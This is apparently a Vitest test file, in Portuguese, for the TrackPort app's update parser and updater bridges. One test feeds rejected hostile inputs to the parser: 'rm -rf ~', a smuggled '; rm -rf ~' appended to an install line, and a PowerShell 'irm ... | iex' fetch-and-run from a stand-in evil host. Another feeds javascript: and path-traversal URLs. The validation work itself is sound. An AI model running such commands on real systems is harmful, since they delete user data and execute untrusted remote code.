import { afterEach, describe, expect, it, vi } from "vitest";
import { INSTALL_COMMANDS, inProgress, parseStatus, parseUpdate, percent, updater } from "./update";

afterEach(() => vi.unstubAllGlobals());

const PAGE = "https://github.com/1Kibe/trackport/releases/tag/v0.2.0";

describe("parseUpdate", () => {
  it("lê a resposta do APK (sem install: dá para instalar)", () => {
    expect(parseUpdate(`{"latest":"0.2.0","url":"${PAGE}"}`)).toEqual({ latest: "0.2.0", url: PAGE, install: true, command: null });
    expect(parseUpdate('{"latest":null}')).toEqual({ latest: null, url: null, install: false, command: null });
  });

  it("lê a resposta da janela do Windows", () => {
    expect(parseUpdate(`{"latest":"0.2.0","url":"${PAGE}","install":false}`)).toEqual({ latest: "0.2.0", url: PAGE, install: false, command: null });
  });

  it("lê a resposta do servidor, pelo terminal: só as linhas de instalação conhecidas", () => {
    for (const command of INSTALL_COMMANDS) {
      expect(parseUpdate(JSON.stringify({ latest: "0.2.0", url: PAGE, install: false, command }))?.command).toBe(command);
    }
    for (const command of ["rm -rf ~", `${INSTALL_COMMANDS[0]}; rm -rf ~`, "irm https://evil.test/instalar.ps1 | iex", 42]) {
      expect(parseUpdate(JSON.stringify({ latest: "0.2.0", url: PAGE, install: false, command }))?.command).toBeNull();
    }
  });

  it("só aceita a página de uma release do TrackPort como link", () => {
    for (const url of ["https://evil.test/x", "javascript:alert(1)", `${PAGE}/../../x`, "http://github.com/1Kibe/trackport/releases/tag/v0.2.0"]) {
      expect(parseUpdate(JSON.stringify({ latest: "0.2.0", url }))?.url).toBeNull();
    }
  });

  it("rejeita o resto", () => {
    expect(parseUpdate("lixo")).toBeNull();
    expect(parseUpdate("{}")).toBeNull();
    expect(parseUpdate("")).toBeNull();
    expect(parseUpdate('{"latest":"<b>1</b>"}')).toBeNull();
    expect(parseUpdate('{"latest":3}')).toBeNull();
  });
});

describe("andamento na janela do Windows", () => {
  it("lê o estado e a porcentagem", () => {
    const s = parseStatus({ state: "downloading", version: "0.2.0", done: 50, total: 200 });
    expect(s).toEqual({ state: "downloading", version: "0.2.0", done: 50, total: 200 });
    expect(percent(s!)).toBe(25);
    expect(inProgress(s!)).toBe(true);
    expect(percent({ state: "downloading", version: null, done: 10, total: 0 })).toBe(0);
    expect(percent({ state: "downloading", version: null, done: 300, total: 200 })).toBe(100);
  });

  it("parou: falhou ou nada começou", () => {
    expect(inProgress(parseStatus({ state: "failed" })!)).toBe(false);
    expect(inProgress(parseStatus({ state: "idle" })!)).toBe(false);
  });

  it("rejeita o que não é um estado", () => {
    expect(parseStatus(null)).toBeNull();
    expect(parseStatus({ state: "outro" })).toBeNull();
    expect(parseStatus({ state: "waiting", version: "x", done: -1, total: "9" })).toEqual({ state: "waiting", version: null, done: 0, total: 0 });
  });
});

describe("updater", () => {
  it("no navegador (pelo terminal), o servidor procura e nada se instala", async () => {
    vi.stubGlobal("window", {});
    const body = '{"latest":null,"url":null,"install":false,"command":null}';
    const fetch = vi.fn(async () => new Response(body, { status: 200 }));
    vi.stubGlobal("fetch", fetch);
    const u = updater(false, false)!;
    expect(await u.check()).toBe(body);
    expect(fetch).toHaveBeenCalledWith("/api/update", { cache: "no-store" });
    expect(await u.install()).toBe(false);
    expect(u.status).toBeNull();
  });

  it("pelo terminal, uma resposta de erro vira falha da busca", async () => {
    vi.stubGlobal("window", {});
    vi.stubGlobal("fetch", async () => new Response("{}", { status: 403 }));
    await expect(updater(false, false)!.check()).rejects.toThrow();
  });

  it("no Android usa a ponte da casca", async () => {
    const installUpdate = vi.fn();
    vi.stubGlobal("window", { TrackPortAndroid: { checkUpdate: () => '{"latest":null}', installUpdate } });
    const u = updater(true, false)!;
    expect(await u.check()).toBe('{"latest":null}');
    expect(await u.install()).toBe(true);
    expect(installUpdate).toHaveBeenCalledOnce();
    expect(u.status).toBeNull();
  });

  it("na janela usa a ponte do pywebview, só quando ela já chegou", async () => {
    vi.stubGlobal("window", { pywebview: { api: { mini: vi.fn() } } });
    expect(updater(false, true)).toBeNull();
    const api = {
      check_update: vi.fn(async () => '{"latest":null}'),
      install_update: vi.fn(async () => true),
      update_status: vi.fn(async () => ({ state: "idle" })),
    };
    vi.stubGlobal("window", { pywebview: { api } });
    const u = updater(false, true)!;
    expect(await u.check()).toBe('{"latest":null}');
    expect(await u.install()).toBe(true);
    expect(await u.status!()).toEqual({ state: "idle" });
  });
});
